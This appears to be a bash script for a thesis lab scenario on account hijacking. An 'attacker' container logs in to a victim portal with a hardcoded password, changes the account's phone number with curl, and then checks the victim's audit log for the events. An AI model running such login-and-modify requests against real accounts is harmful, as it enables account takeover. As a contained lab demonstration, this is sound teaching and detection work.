#!/bin/bash
source /tmp/ev_header.sh
clear
H 'DATN LAB — B2 ACCOUNT HIJACKING'
echo 'Run: EVID-20261202 | attacker 172.26.0.3'
PASS='Us3r01_DATN!2026'
echo
C 'curl -X POST /login; curl -X POST /profile'
docker exec -i web-attk-identity-session-hijacking.attacker.student bash -s <<INNER
BASE=http://172.26.0.2:8000
curl -s -o /dev/null -w 'login: HTTP %{http_code}\n' -c /tmp/live.jar -X POST "\$BASE/login" --data-urlencode 'username=user01@datn.local' --data-urlencode 'password=$PASS'
curl -s -o /dev/null -w 'profile: HTTP %{http_code}\n' -b /tmp/live.jar -c /tmp/live.jar -X POST "\$BASE/profile" --data-urlencode 'phone=+84-900-000-000'
INNER
echo
S '[AUDIT LOG]'
C 'jq select login_success/profile_updated | tail -2'
docker exec web-attk-identity-session-hijacking.victim-portal.student jq -r 'select(.event_type=="login_success" or .event_type=="profile_updated") | "\(.event_type) src=\(.src_ip) jti=\(.jti)"' /var/log/datn/app.jsonl | tail -2
echo
echo 'Expected: login/profile 303 from .3'
